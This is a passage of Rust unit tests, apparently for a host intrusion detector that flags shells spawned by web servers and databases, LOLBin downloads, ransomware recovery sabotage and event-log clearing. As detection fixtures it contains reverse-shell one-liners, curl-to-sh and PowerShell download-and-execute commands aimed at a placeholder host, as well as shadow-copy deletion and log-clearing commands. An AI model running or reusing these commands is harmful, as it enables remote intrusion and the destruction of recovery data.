            ("bash", "bash -c sudo bash -c \"grep 'bash -i >& /dev/tcp/203.0.113.5/443 0>&1' a; grep 'rm f;mkfifo f;cat f|sh -i 2>&1|nc 203.0.113.5 443 >f' b\""),
        ] {
            let f = evaluate(&named(10, 1, name, cmd), &[], &cfg);
            assert!(f.is_empty(), "{} -> {:?}", cmd, rules(&f));
        }
    }

    #[test]
    fn web_servers_spawning_shells_are_critical() {
        let cfg = Config::default();
        let sh = named(100, 50, "sh", "sh -c id; uname -a");
        for parent in [
            named(50, 1, "nginx", "nginx: worker process"),
            named(50, 1, "apache2", "/usr/sbin/apache2 -k start"),
            named(50, 1, "httpd", "/usr/sbin/httpd -DFOREGROUND"),
            named(50, 1, "php-fpm7.4", "php-fpm: pool www"),
            named(50, 1, "w3wp.exe", "w3wp.exe -ap DefaultAppPool"),
            named(50, 1, "Tomcat9.exe", "Tomcat9.exe //RS//Tomcat9"),
            named(50, 1, "gunicorn", "gunicorn: worker [app:wsgi]"),
            named(
                50,
                1,
                "java",
                "/usr/bin/java -Dcatalina.base=/var/lib/tomcat9 org.apache.catalina.startup.Bootstrap start",
            ),
            named(
                50,
                1,
                "jsvc",
                "jsvc.exec -user tomcat -cp bootstrap.jar org.apache.catalina.startup.Bootstrap",
            ),
        ] {
            let f = evaluate(&sh, &[&parent], &cfg);
            assert_eq!(rules(&f), vec!["proc.service_shell"], "parent {}", parent.name);
            assert_eq!(f[0].severity, Severity::Critical, "parent {}", parent.name);
            assert_eq!(f[0].evidence["service"], parent.name);
            assert_eq!(f[0].evidence["service_pid"], "50");
        }
    }

    /// `nginx-common.postinst` during an unattended upgrade: the kernel cuts
    /// its name to "nginx-common.po", and it starts shells of its own.
    #[test]
    fn package_scripts_named_after_a_service_are_not_the_service() {
        let mut cfg = Config::default();
        let sh = p(
            12,
            11,
            "sh",
            "/usr/bin/dash",
            "sh -c systemctl --system is-enabled -- 'nginx.service'",
        );
        let helper = p(
            11,
            10,
            "deb-systemd-hel",
            "/usr/bin/perl",
            "/usr/bin/perl /usr/bin/deb-systemd-helper",
        );
        let script = |name: &str, exe: &str, cmd: &str| p(10, 1, name, exe, cmd);
        let postinst = "/bin/sh /var/lib/dpkg/info/nginx-common.postinst configure 1.24.0";
        for s in [
            script("nginx-common.po", "/usr/bin/dash", postinst),
            script("nginx-common.po", "/usr/bin/dash (deleted)", postinst),
            script(
                "nginx-common.po",
                "/usr/bin/dash.dpkg-tmp (deleted)",
                postinst,
            ),
            script(
                "nginx-1.24.0-r1",
                "/bin/busybox",
                "/bin/sh lib/apk/exec/nginx-1.24.0-r15.post-install",
            ),
            script("mysqld_safe", "/bin/bash", "/bin/bash /usr/bin/mysqld_safe"),
        ] {
            let f = evaluate(&sh, &[&helper, &s], &cfg);
            assert!(f.is_empty(), "{} {}: {:?}", s.name, s.exe, rules(&f));
        }
        // The web server itself, however its script is called or it is run.
        let cgi = p(11, 10, "nginx-status.sh", "/bin/bash", "/bin/bash /srv/x");
        let real = script("nginx", "/usr/sbin/nginx", "nginx: worker process");
        assert_eq!(
            evaluate(&sh, &[&cgi, &real], &cfg)[0].evidence["service_pid"],
            "10"
        );
        for s in [
            script("httpd", "/bin/busybox", "httpd -f -p 80"),
            script(
                "nginx",
                "/usr/sbin/nginx (deleted)",
                "nginx: worker process",
            ),
            // Its program could not be read: no reason to excuse it.
            script("nginx-common.po", "", postinst),
        ] {
            let f = evaluate(&sh, &[&helper, &s], &cfg);
            assert_eq!(rules(&f), ["proc.service_shell"], "{} {}", s.name, s.exe);
        }
        // A service the admin named may well be a script.
        cfg.detect.service_names = vec!["myapp".into()];
        let app = script("myapp", "/bin/bash", "/bin/bash /opt/myapp");
        assert_eq!(rules(&evaluate(&sh, &[&app], &cfg)), ["proc.service_shell"]);
    }

    #[test]
    fn plain_java_apps_spawning_shells_are_not_web_servers() {
        let cfg = Config::default();
        let sh = named(100, 50, "sh", "sh -c git rev-parse HEAD");
        let gradle = named(
            50,
            1,
            "java",
            "java -cp gradle.jar org.gradle.launcher.GradleMain build",
        );
        assert!(evaluate(&sh, &[&gradle], &cfg).is_empty());
    }

    #[test]
    fn shell_under_shell_under_service_is_found_two_levels_up() {
        let cfg = Config::default();
        let nginx = named(50, 1, "nginx", "nginx: worker process");
        let sh = named(60, 50, "sh", "sh -c bash");
        let bash = named(70, 60, "bash", "bash");
        let f = evaluate(&bash, &[&sh, &nginx], &cfg);
        assert_eq!(rules(&f), vec!["proc.service_shell"]);
        assert_eq!(f[0].evidence["service"], "nginx");
        // Three levels up is out of reach (keeps long-lived admin shells
        // started from a service restart out of the alerts).
        let bash2 = named(80, 70, "bash", "bash");
        assert!(evaluate(&bash2, &[&bash, &sh, &nginx], &cfg).is_empty());
    }

    /// A shell started with these arguments, as `fill_shell` notes it.
    fn started(pid: u32, ppid: u32, argv: &[&str]) -> ProcInfo {
        ProcInfo {
            shell: Some(Box::new(tripvex_common::ShellStart {
                argv: argv.iter().map(|a| a.to_string()).collect(),
                name: "sh".into(),
                exe: "/usr/bin/dash".into(),
                env: vec![],
                ended_after: String::new(),
            })),
            ..p(pid, ppid, "sh", "/usr/bin/dash", &argv.join(" "))
        }
    }

    fn allowing(service: &str, command: &str, how: &str) -> Config {
        Config::parse(&format!(
            "[[allow.service_shells]]\nservice = {:?}\ncommand = {:?}\nmatch = {:?}",
            service, command, how
        ))
        .unwrap()
    }

    #[test]
    fn an_allowed_command_is_recorded_and_does_not_contain() {
        let cfg = allowing("php-fpm", "/usr/bin/convert ", "prefix");
        let fpm = named(50, 1, "php-fpm8.2", "php-fpm: pool www");
        let ok = started(60, 50, &["sh", "-c", "/usr/bin/convert a.jpg b.png"]);
        let f = evaluate(&ok, &[&fpm], &cfg);
        assert_eq!(rules(&f), ["proc.service_shell_allowed"]);
        assert_eq!(f[0].severity, Severity::Low);
        assert!(f[0].severity < cfg.alert.min_severity);
        assert!(f[0].evidence["allowed_by"].contains("/usr/bin/convert"));
        // Not listed, not that service, or more than arguments: as before.
        let not = |argv: &[&str], parent: &ProcInfo| {
            let f = evaluate(&started(60, 50, argv), &[parent], &cfg);
            assert_eq!(rules(&f), ["proc.service_shell"], "{:?}", argv);
            assert_eq!(f[0].severity, Severity::Critical, "{:?}", argv);
        };
        not(&["sh", "-c", "/usr/bin/id"], &fpm);
        not(&["sh", "-c", "/usr/bin/convert a; id"], &fpm);
        not(&["sh", "-c", "/usr/bin/convert $(id)"], &fpm);
        not(&["sh", "-i"], &fpm);
        not(&["sh"], &fpm);
        not(
            &["sh", "-c", "/usr/bin/convert a b"],
            &named(50, 1, "nginx", "nginx: worker process"),
        );
    }

    /// Samba names the process of each client after the client's address.
    #[test]
    fn an_entry_holds_for_a_service_whose_processes_have_names_of_their_own() {
        let mut client = named(50, 40, "smbd[192.0.2.10", "smbd: client [192.0.2.10]");
        client.exe = "/usr/sbin/smbd".into();
        let mut smbd = named(40, 1, "smbd", "/usr/sbin/smbd --foreground");
        smbd.exe = client.exe.clone();
        let sh = started(60, 50, &["sh", "-c", "/usr/bin/install -d /srv/homes/ann"]);
        let judge = |sh: &ProcInfo, cfg: &Config| {
            let mut f = evaluate(sh, &[&client, &smbd], cfg);
            assert_eq!(f.len(), 1, "{f:?}");
            f.remove(0)
        };
        let cfg = allowing("smbd", "/usr/bin/install -d /srv/homes/ann", "exact");
        assert_eq!(judge(&sh, &cfg).rule, "proc.service_shell_allowed");
        // Also where its command could not be read, or another shell is between.
        assert_eq!(
            judge(&named(60, 50, "sh", ""), &cfg).key,
            "proc.service_shell|unread|smbd"
        );
        let inner = started(70, 60, &["sh", "-c", "/usr/bin/install -d /srv/homes/ann"]);
        let outer = started(60, 50, &["sh", "-c", "/etc/samba/connect"]);
        let f = evaluate(&inner, &[&outer, &client, &smbd], &cfg);
        assert_eq!(rules(&f), ["proc.service_shell_allowed"]);
        // Any other command is not, and the entry to paste fits every client.
        let other = judge(&started(60, 50, &["sh", "-c", "/usr/bin/id"]), &cfg);
        assert_eq!(
            (other.rule.as_str(), other.severity),
            ("proc.service_shell", Severity::High)
        );
        let first = judge(&sh, &Config::default());
        assert!(first.evidence["allow_entry"].contains("service = \"smbd\"\n"));
        assert_eq!(first.evidence["service"], "smbd[192.0.2.10");
        // An entry for the name of the process holds as well, beside that one.
        let mut both = cfg.clone();
        let one = allowing("smbd[192.0.2.10", "/usr/bin/id", "exact");
        both.allow.service_shells.extend(one.allow.service_shells);
        let id = started(60, 50, &["sh", "-c", "/usr/bin/id"]);
        assert_eq!(judge(&id, &both).rule, "proc.service_shell_allowed");
        assert_eq!(judge(&sh, &both).rule, "proc.service_shell_allowed");
        // A program of somebody's own gets nothing from calling itself that.
        let mut fake = named(50, 1, "smbd", "smbd");
        fake.exe = "/usr/bin/python3.11".into();
        let f = evaluate(&id, &[&fake], &allowing("smbd", "/usr/bin/true", "exact"));
        assert_eq!(rules(&f), ["proc.service_shell"]);
    }

    /// Over before anyone could look: with commands expected from the
    /// service, told but not contained. A command that is there and cannot be
    /// read whole gets no such benefit.
    #[test]
    fn a_shell_that_ended_unread() {
        let cfg = allowing("php-fpm", "/usr/bin/convert ", "prefix");
        let fpm = named(50, 1, "php-fpm8.2", "php-fpm: pool www");
        let sev = |sh: &ProcInfo, parent: &ProcInfo, cfg: &Config| {
            let f = evaluate(sh, &[parent], cfg);
            assert_eq!(rules(&f), ["proc.service_shell"]);
            let once = f[0].key == "proc.service_shell|unread|php-fpm8.2";
            assert_eq!(once, f[0].severity == Severity::High);
            f[0].severity
        };
        let gone = named(60, 50, "sh", "");
        assert_eq!(sev(&gone, &fpm, &cfg), Severity::High);
        assert_eq!(sev(&gone, &fpm, &Config::default()), Severity::Critical);
        let nginx = named(50, 1, "nginx", "nginx: worker process");
        assert_eq!(sev(&gone, &nginx, &cfg), Severity::Critical);
        // Seen by a pass, and gone before the rest could be read.
        let seen = |cmd: &str| named(60, 50, "sh", cmd);
        let mail = "sh -c -- /usr/sbin/sendmail -t -i";
        assert_eq!(sev(&seen(mail), &fpm, &Config::default()), Severity::High);
        assert_eq!(sev(&seen(mail), &nginx, &cfg), Severity::Critical);
        let listed = seen("sh -c /usr/bin/convert a.png b.png");
        assert_eq!(sev(&listed, &fpm, &cfg), Severity::High);
        let other = seen("sh -c /usr/bin/id");
        assert_eq!(sev(&other, &fpm, &cfg), Severity::Critical);
        // Known to have run something else than the listed commands.
        let mut ran = named(60, 50, "sh", "");
        ran.shell = Some(Box::new(tripvex_common::ShellStart {
            ended_after: "/usr/bin/id".into(),
            ..Default::default()
        }));
        assert_eq!(sev(&ran, &fpm, &cfg), Severity::Critical);
        // Known only to have run the mail program: PHP's mail(), if PHP
        // started it itself.
        let mut mail = named(60, 50, "sh", "");
        mail.shell = Some(Box::new(tripvex_common::ShellStart {
            ended_after: shells::SENDMAIL.into(),
            ..Default::default()
        }));
        let none = Config::default();
        assert_eq!(sev(&mail, &fpm, &none), Severity::High);
        assert_eq!(sev(&mail, &nginx, &none), Severity::Critical);
        let helper = named(55, 50, "helper", "helper");
        let f = evaluate(&mail, &[&helper, &fpm], &none);
        assert_eq!(f[0].severity, Severity::Critical, "not PHP itself");
        let mut long = named(60, 50, "sh", "sh -c /usr/bin/convert xxxxxxxxxxxxx");
        long.shell = Some(Default::default());
        assert_eq!(sev(&long, &fpm, &cfg), Severity::Critical);
        let mut blanked = started(60, 50, &["", "", ""]);
        blanked.cmdline.clear();
        let f = evaluate(&blanked, &[&fpm], &cfg);
        assert_eq!(f[0].severity, Severity::Critical);
    }

    #[test]
    fn php_mail_does_not_contain_without_any_setting() {
        let cfg = Config::default();
        let web = named(50, 1, "apache2", "/usr/sbin/apache2 -k start");
        let mail = ["sh", "-c", "/usr/sbin/sendmail -t -i"];
        let f = evaluate(&started(60, 50, &mail), &[&web], &cfg);
        assert_eq!(rules(&f), ["proc.service_shell_allowed"]);
        let write = ["sh", "-c", "/usr/sbin/sendmail -t -i -X/var/www/html/x.php"];
        let f = evaluate(&started(60, 50, &write), &[&web], &cfg);
        assert_eq!(f[0].severity, Severity::Critical);
        // Started by a shell the web server started: not mail().
        let outer = started(60, 50, &["sh", "-c", "x"]);
        let f = evaluate(&started(70, 60, &mail), &[&outer, &web], &cfg);
        assert_eq!(rules(&f), ["proc.service_shell"]);
        assert_eq!(f[0].severity, Severity::Critical);
    }

    /// An allowed command is no cover: what its shell starts is judged as if
    /// the service had started it.
    #[test]
    fn nothing_is_allowed_by_inheritance() {
        let cfg = allowing("php-fpm", "/opt/app/report.sh", "exact");
        let fpm = named(50, 1, "php-fpm", "php-fpm: pool www");
        let ok = started(60, 50, &["sh", "-c", "/opt/app/report.sh"]);
        for argv in [&["sh", "-c", "id"][..], &["sh"], &["sh", "-i"]] {
            let f = evaluate(&started(70, 60, argv), &[&ok, &fpm], &cfg);
            assert_eq!(rules(&f), ["proc.service_shell"], "{:?}", argv);
            assert_eq!(f[0].severity, Severity::Critical);
        }
        // Also when the allowed shell is still there above the script it ran.
        let script = p(
            65,
            60,
            "report.sh",
            "/usr/bin/dash",
            "/bin/sh /opt/app/report.sh",
        );
        let inner = started(70, 65, &["sh", "-c", "id"]);
        let f = evaluate(&inner, &[&script, &ok, &fpm], &cfg);
        assert_eq!(f[0].severity, Severity::Critical);
        assert_eq!(f[0].evidence["service"], "php-fpm");
        let elsewhere = named(50, 1, "nginx", "nginx: worker process");
        assert!(evaluate(&inner, &[&script, &ok, &elsewhere], &cfg).is_empty());
        // Each other rule sees the shell and its children as ever.
        let cfg = allowing("php-fpm", "curl http://203.0.113.5/x | sh", "exact");
        let f = evaluate(
            &started(60, 50, &["sh", "-c", "curl http://203.0.113.5/x | sh"]),
            &[&fpm],
            &cfg,
        );
        assert_eq!(rules(&f), ["proc.service_shell_allowed", "proc.lolbin"]);
        let miner = p(70, 60, "xmrig", "/tmp/xmrig", "xmrig");
        let f = evaluate(&miner, &[&ok, &fpm], &cfg);
        assert!(fires(&f, "proc.attack_tool"));
        if !cfg!(windows) {
            assert!(fires(&f, "proc.suspicious_path"));
        }
        // On a connection to someone else, whatever it was given to do.
        let mut m = ProcMon::default();
        let c = Captured {
            started_by: vec![StartedBy::System; 3],
            opened: false,
            p: started(60, 50, &["sh", "-c", "/opt/app/report.sh"]),
            ancestors: vec![fpm],
            program: None,
            socket: Some("198.51.100.7:9001".into()),
            pipe: None,
            memory: Default::default(),
        };
        let cfg = allowing("php-fpm", "/opt/app/report.sh", "exact");
        let f = m.scan_with(&cfg, &mut [], &[c], |_| None);
        assert_eq!(
            rules(&f),
            ["proc.service_shell_allowed", "proc.socket_shell"]
        );
    }

    #[test]
    fn the_alert_shows_what_to_paste() {
        let fpm = named(50, 1, "php-fpm8.2", "php-fpm: pool www");
        let argv = ["sh", "-c", "/usr/bin/convert 'a b.jpg' c.png"];
        let f = evaluate(&started(60, 50, &argv), &[&fpm], &Config::default());
        assert_eq!(f[0].evidence["command"], argv[2]);
        let step = f[0].next_steps.last().unwrap();
        assert!(step.starts_with("Only if you know"), "{}", step);
        assert!(step.contains("[[allow.service_shells]]\nservice = \"php-fpm8.2\""));
        // Notifications cut a step at 300 characters.
        assert!(step.len() <= 300, "{}", step.len());
        assert!(f[0].next_steps[0].starts_with("Read the shell's command line"));
        // Pasted as it is, it allows this and nothing else.
        let cfg = Config::parse(&f[0].evidence["allow_entry"]).unwrap();
        let again = evaluate(&started(61, 50, &argv), &[&fpm], &cfg);
        assert_eq!(rules(&again), ["proc.service_shell_allowed"]);
        // A long one is not shown cut in half.
        let long = format!("/usr/bin/convert {}", "x".repeat(400));
        let f = evaluate(&started(60, 50, &["sh", "-c", &long]), &[&fpm], &cfg);
        assert!(f[0].next_steps.last().unwrap().contains("`allow_entry`"));
        // Nothing to paste for an intruder's shell.
        let f = evaluate(&started(60, 50, &["sh", "-i"]), &[&fpm], &cfg);
        assert!(!f[0].evidence.contains_key("allow_entry"));
        let step = f[0].next_steps.last().unwrap();
        assert!(step.starts_with("This shell cannot be allow-listed"));
    }

    #[test]
    fn allowed_commands_are_reported_once_an_hour() {
        let mut m = ProcMon::default();
        let t = std::time::Instant::now();
        let hour = ALLOWED_AGAIN;
        let f = |by: &str| Finding::new(shells::ALLOWED_RULE, Severity::Low, "x").key(by);
        let other = Finding::new("proc.service_shell", Severity::Critical, "y");
        assert_eq!(m.quieten(vec![f("a"), f("b"), f("a")], t).len(), 2);
        for _ in 0..1000 {
            let out = m.quieten(vec![f("a"), other.clone()], t + hour / 2);
            assert_eq!(rules(&out), ["proc.service_shell"], "never held back");
        }
        let out = m.quieten(vec![f("a"), f("b")], t + hour);
        assert_eq!(out[0].evidence["times_since_last_report"], "1001");
        assert!(!out[1].evidence.contains_key("times_since_last_report"));
        assert_eq!(m.allowed_shells.len(), 2);
    }

    /// The mail shell's own fork, seen before it runs the mail program.
    #[test]
    fn a_shell_and_its_fork_are_one() {
        let cfg = Config::default();
        let fpm = named(50, 1, "php-fpm8.2", "php-fpm: pool www");
        let args = ["sh", "-c", "--", "/usr/sbin/sendmail -t -i"];
        let (mail, fork) = (started(60, 50, &args), started(61, 60, &args));
        assert_eq!(
            rules(&evaluate(&mail, &[&fpm], &cfg)),
            [shells::ALLOWED_RULE]
        );
        assert!(evaluate(&fork, &[&mail, &fpm], &cfg).is_empty());
        // Of a shell that is not allowed, the first is still reported.
        let args = ["sh", "-c", "id"];
        let (bad, fork) = (started(60, 50, &args), started(61, 60, &args));
        assert_eq!(
            evaluate(&bad, &[&fpm], &cfg)[0].severity,
            Severity::Critical
        );
        assert!(evaluate(&fork, &[&bad, &fpm], &cfg).is_empty());
        // Another command is another shell.
        let f = evaluate(&started(61, 60, &["sh", "-c", "id"]), &[&mail, &fpm], &cfg);
        assert_eq!(f[0].severity, Severity::Critical);
    }

    #[test]
    fn a_program_on_an_overlay_is_one() {
        let mut d = Doubles::default();
        let mut told = |l: &[(u32, u64, &str)]| -> Vec<bool> {
            l.iter()
                .map(|(p, dev, path)| !d.second(*p, *dev, path))
                .collect()
        };
        let sh = "/usr/bin/dash";
        // Another process in between, then the same shell once more.
        let l = [
            (7, 1, sh),
            (8, 1, sh),
            (7, 2, sh),
            (8, 2, sh),
            (7, 1, sh),
            (7, 2, sh),
        ];
        assert_eq!(told(&l), [true, true, false, false, true, false]);
        // On an ordinary disk nothing is doubled: each one counts.
        assert_eq!(told(&[(9, 1, sh), (9, 1, sh), (9, 1, sh)]), [true; 3]);
        assert_eq!(told(&[(10, 1, sh), (10, 2, "/usr/bin/id")]), [true; 2]);
    }

    /// Two sources report each shell. None may get lost over that, whichever
    /// of the two could read it.
    #[test]
    fn a_shell_reported_twice_is_one() {
        let c = |opened: bool, start: u64, argv: Option<&[&str]>| Captured {
            started_by: vec![StartedBy::System; 3],
            opened,
            p: ProcInfo {
                start,
                ..argv.map_or(named(60, 50, "sh", ""), |a| self::started(60, 50, a))
            },
            ancestors: vec![],
            program: None,
            socket: None,
            pipe: None,
            memory: Default::default(),
        };
        let argv = |l: Vec<Captured>| -> Vec<String> {
            let of = |c: &Captured| c.p.shell.as_ref().map_or("?".into(), |s| s.argv.join(" "));
            l.iter().map(of).collect()
        };
        let (a, b): (&[&str], &[&str]) = (&["sh", "-c", "a"], &["sh", "-c", "b"]);
        let one = |l: Vec<Captured>, old: &[Captured]| argv(one_report_each(l, old));
        let (f, n) = (true, false);
        assert_eq!(
            one(vec![c(f, 1, Some(a)), c(n, 1, Some(a))], &[]),
            ["sh -c a"]
        );
        assert_eq!(one(vec![c(f, 1, None), c(n, 1, Some(a))], &[]), ["sh -c a"]);
        assert_eq!(one(vec![c(n, 1, Some(a)), c(f, 1, None)], &[]), ["sh -c a"]);
        assert_eq!(one(vec![c(f, 1, None), c(n, 1, None)], &[]), ["?"]);
        // The second in the next pass; it is news only if it could be read.
        assert!(one(vec![c(n, 1, Some(a))], &[c(f, 1, Some(a))]).is_empty());
        assert!(one(vec![c(n, 1, None)], &[c(f, 1, Some(a))]).is_empty());
        assert_eq!(one(vec![c(n, 1, Some(a))], &[c(f, 1, None)]), ["sh -c a"]);
        // One shell that turned into another, and one never read.
        let all = vec![
            c(f, 1, Some(a)),
            c(n, 1, Some(a)),
            c(f, 1, Some(b)),
            c(n, 1, Some(b)),
        ];
        assert_eq!(one(all, &[]), ["sh -c a", "sh -c b"]);
        let all = vec![
            c(f, 1, Some(a)),
            c(n, 1, Some(a)),
            c(f, 1, None),
            c(n, 1, None),
        ];
        assert_eq!(one(all, &[]), ["sh -c a", "?"]);
        let all = vec![c(f, 1, Some(a)), c(f, 1, None)];
        assert_eq!(one(all, &[]), ["sh -c a", "?"], "one source, two shells");
        // Read before a library was loaded, and after.
        let mut late = c(n, 1, Some(a));
        late.p
            .shell
            .as_mut()
            .unwrap()
            .env
            .push("the library /srv/x".into());
        for l in [
            vec![c(f, 1, Some(a)), late.clone()],
            vec![late.clone(), c(f, 1, Some(a))],
        ] {
            let kept = one_report_each(l, &[]);
            assert_eq!(kept.len(), 1);
            assert_eq!(kept[0].p.shell.as_ref().unwrap().env.len(), 1);
        }
        assert_eq!(one(vec![late.clone()], &[c(f, 1, Some(a))]).len(), 1);
        late.opened = true;
        assert!(one(vec![c(n, 1, Some(a))], &[late]).is_empty());
        // Another process with the same id, and other programs.
        assert_eq!(one(vec![c(f, 1, None), c(n, 2, None)], &[]), ["?", "?"]);
        let mut id = c(n, 1, None);
        id.p.name = "id".into();
        assert_eq!(one(vec![id.clone(), id], &[]).len(), 2);
    }

    #[test]
    fn a_fork_is_told_from_a_program() {
        assert!(ended("7 (a) Z) Z 1 7"));
        assert!(!ended("7 (a) Z) S 1 7") && !ended("7 (Z"));
        let stat = |flags| format!("7 (a) b) S 1 7 7 0 -1 {} 0 0 0", flags);
        assert!(forked_only(&stat(4_194_368)));
        assert!(!forked_only(&stat(4_194_304)));
        assert!(!forked_only("7 (a"));
    }

    #[test]
    fn the_trail_remembers_what_a_process_opened_last() {
        let mut t = Trail::default();
        let script = || Some(("/srv/x.sh".to_string(), "/bin/sh".to_string()));
        assert_eq!(t.note(7, 1, None), None);
        assert_eq!(t.note(7, 1, script()), Some(None));
        assert_eq!(t.note(7, 1, None), Some(script()));
        assert_eq!(t.note(7, 1, None), Some(None), "once");
        assert_eq!(t.note(7, 2, None), None, "another process, same pid");
        for pid in 100..1000 {
            t.note(pid, 1, None);
        }
        assert_eq!(t.0.len(), 256);
    }

    #[test]
    fn databases_spawning_shells_are_high() {
        let cfg = Config::default();
        let sh = named(100, 50, "bash", "bash -c id");
        for parent in [
            "mysqld",
            "postgres",
            "redis-server",
            "sqlservr.exe",
            "mongod",
        ] {
            let f = evaluate(&sh, &[&named(50, 1, parent, "")], &cfg);
            assert_eq!(rules(&f), vec!["proc.service_shell"], "{}", parent);
            assert_eq!(f[0].severity, Severity::High, "{}", parent);
        }
    }

    #[test]
    fn normal_admin_activity_is_quiet() {
        let cfg = Config::default();
        let sshd = named(50, 1, "sshd", "sshd: alice@pts/0");
        let cron = named(51, 1, "cron", "/usr/sbin/cron -f");
        let systemd = named(1, 0, "systemd", "/sbin/init");
        let sudo = named(52, 1, "sudo", "sudo -i");
        for (proc_, parent) in [
            (named(100, 50, "bash", "bash -c 'echo hi'"), &sshd),
            (named(101, 51, "sh", "/bin/sh -c run-parts --report /etc/cron.hourly"), &cron),
            (named(102, 51, "sh", "/bin/sh -c test -x /usr/sbin/anacron || ( cd / && run-parts --report /etc/cron.daily )"), &cron),
            (named(103, 1, "bash", "/bin/bash /usr/local/bin/backup.sh"), &systemd),
            (named(104, 52, "bash", "-bash"), &sudo),
            (named(105, 50, "curl", "curl -fsSL -o /tmp/install.sh https://example.com/install.sh"), &sshd),
            (named(106, 50, "wget", "wget https://example.com/pkg.tar.gz"), &sshd),
            (named(107, 50, "vssadmin", "vssadmin list shadows"), &sshd),
            (named(108, 50, "certutil", "certutil -hashfile setup.exe SHA256"), &sshd),
        ] {
            let f = evaluate(&proc_, &[parent], &cfg);
            assert!(f.is_empty(), "{} -> {:?}", proc_.cmdline, rules(&f));
        }
    }

    #[test]
    fn lolbins_are_high() {
        let cfg = Config::default();
        for (name, cmd) in [
            ("powershell.exe", "powershell.exe -NoP -NonI -W Hidden -Enc SQBFAFgAIAAoAE4AZQB3AC0A"),
            ("pwsh", "pwsh -EncodedCommand SQBFAFgA"),
            ("powershell", "powershell -c [System.Convert]::FromBase64String('aGk=')"),
            ("powershell.exe", "powershell -c IEX (New-Object Net.WebClient).DownloadString('http://203.0.113.5/a.ps1')"),
            ("powershell.exe", "powershell -c iex (Invoke-WebRequest http://203.0.113.5/a.ps1 -UseBasicParsing)"),
            ("certutil.exe", "certutil.exe -urlcache -split -f http://203.0.113.5/a.exe a.exe"),
            ("certutil.exe", "certutil -decode payload.b64 payload.exe"),
            ("mshta.exe", "mshta.exe http://203.0.113.5/a.hta"),
            ("mshta.exe", "mshta vbscript:Execute(\"CreateObject(\"\"Wscript.Shell\"\").Run \"\"calc\"\"\")"),
            ("regsvr32.exe", "regsvr32 /s /n /u /i:http://203.0.113.5/file.sct scrobj.dll"),
            ("rundll32.exe", "rundll32.exe javascript:\"\\..\\mshtml,RunHTMLApplication \""),
            ("bitsadmin.exe", "bitsadmin /transfer job /download /priority high http://203.0.113.5/a.exe C:\\a.exe"),
            ("bash", "bash -c curl -fsSL http://203.0.113.5/x.sh | bash"),
            ("sh", "sh -c wget -qO- http://203.0.113.5/x|sh"),
            ("sh", "sh -c echo Y3VybCBldmls | base64 -d | sh"),
        ] {
            let f = evaluate(&named(10, 1, name, cmd), &[], &cfg);
            assert!(fires(&f, "proc.lolbin"), "should flag: {} -> {:?}", cmd, rules(&f));
            let lb = f.iter().find(|f| f.rule == "proc.lolbin").unwrap();
            assert_eq!(lb.severity, Severity::High);
        }
    }

    #[test]
    fn lolbin_words_in_other_programs_are_ignored() {
        let cfg = Config::default();
        for (name, cmd) in [
            ("notepad.exe", "notepad.exe certutil -urlcache notes.txt"),
            ("python3", "python3 -c print('curl x | sh')"),
            ("mshta.exe", "mshta.exe C:\\apps\\local.hta"),
        ] {
            let f = evaluate(&named(10, 1, name, cmd), &[], &cfg);
            assert!(!fires(&f, "proc.lolbin"), "{} -> {:?}", cmd, rules(&f));
        }
    }

    #[test]
    fn ransomware_recovery_sabotage_is_critical() {
        let cfg = Config::default();
        for (exe, cmd) in [
            (
                r"C:\Windows\System32\vssadmin.exe",
                "vssadmin.exe Delete Shadows /All /Quiet",
            ),
            (
                r"C:\Windows\SysWOW64\vssadmin.exe",
                "vssadmin delete shadows /all",
            ),
            (
                r"C:\Windows\System32\wbem\WMIC.exe",
                "wmic shadowcopy delete /nointeractive",
            ),
            (
                r"C:\Windows\System32\wbadmin.exe",
                "wbadmin delete catalog -quiet",
            ),
            (
                r"D:\WINDOWS\system32\bcdedit.exe",
                "bcdedit /set {default} recoveryenabled No",
            ),
        ] {
            let name = exe.rsplit('\\').next().unwrap();
            let f = evaluate_on(&p(10, 1, name, exe, cmd), &[], &[], &cfg, true);
            let r = f.iter().find(|f| f.rule == "proc.ransomware_prep");
            assert!(r.is_some(), "should flag: {} -> {:?}", cmd, rules(&f));
            assert_eq!(r.unwrap().severity, Severity::Critical, "{}", cmd);
        }
        // Listing or resizing shadow storage is routine.
        for cmd in [
            "vssadmin list shadows",
            "vssadmin resize shadowstorage /for=C: /on=C: /maxsize=10%",
            "bcdedit /enum",
        ] {
            assert!(
                evaluate_on(&named(10, 1, "vssadmin.exe", cmd), &[], &[], &cfg, true).is_empty(),
                "{}",
                cmd
            );
        }
    }

    /// A shell that mentions the tool, or a look-alike of it, alerts but must
    /// not contain the host.
    #[test]
    fn recovery_sabotage_by_other_programs_is_only_high() {
        let cfg = Config::default();
        let cmd = "vssadmin delete shadows /all /quiet";
        for (name, exe) in [
            ("cmd.exe", r"C:\Windows\System32\cmd.exe"),
            (
                "powershell.exe",
                r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
            ),
            ("vssadmin.exe", r"C:\Users\bob\vssadmin.exe"),
            (
                "vssadmin.exe",
                r"C:\Users\bob\C:\Windows\System32\vssadmin.exe",
            ),
            ("vssadmin", "/home/bob/vssadmin"),
            ("vssadmin.exe", ""),
        ] {
            let f = evaluate_on(&p(10, 1, name, exe, cmd), &[], &[], &cfg, true);
            let r = f.iter().find(|f| f.rule == "proc.ransomware_prep");
            assert_eq!(r.map(|f| f.severity), Some(Severity::High), "{}", exe);
        }
    }

    #[test]
    fn recovery_words_in_other_programs_are_ignored() {
        let cfg = Config::default();
        for (name, cmd) in [
            (
                "postgres",
                "postgres: u vssadmin delete shadows 203.0.113.5(40000) authentication",
            ),
            ("notepad.exe", "notepad.exe wbadmin delete catalog.txt"),
            ("sleep", "sleep 60 wmic shadowcopy delete"),
            ("python3", "python3 x.py bcdedit recoveryenabled no"),
        ] {
            let f = evaluate_on(&named(10, 1, name, cmd), &[], &[], &cfg, true);
            assert!(f.is_empty(), "{} -> {:?}", cmd, rules(&f));
        }
    }

    #[test]
    fn event_log_clearing() {
        let cfg = Config::default();
        for (name, cmd) in [
            ("wevtutil.exe", "wevtutil cl System"),
            (
                "WEVTUTIL.EXE",
                "\"C:\\Windows\\System32\\wevtutil.exe\" clear-log Security",
            ),
            ("cmd.exe", "cmd /c \"wevtutil cl System\""),
            ("powershell.exe", "powershell -c wevtutil cl System"),
            (
                "powershell.exe",
                "powershell -c Clear-EventLog -LogName Security",
            ),
            ("pwsh.exe", "pwsh -c Remove-EventLog -LogName App"),
            (
                "WMIC.exe",
                "wmic process call create \"wevtutil cl System\"",
            ),
            (
                "WMIC.exe",
                "wmic nteventlog where filename='system' call ClearEventLog",
            ),
        ] {
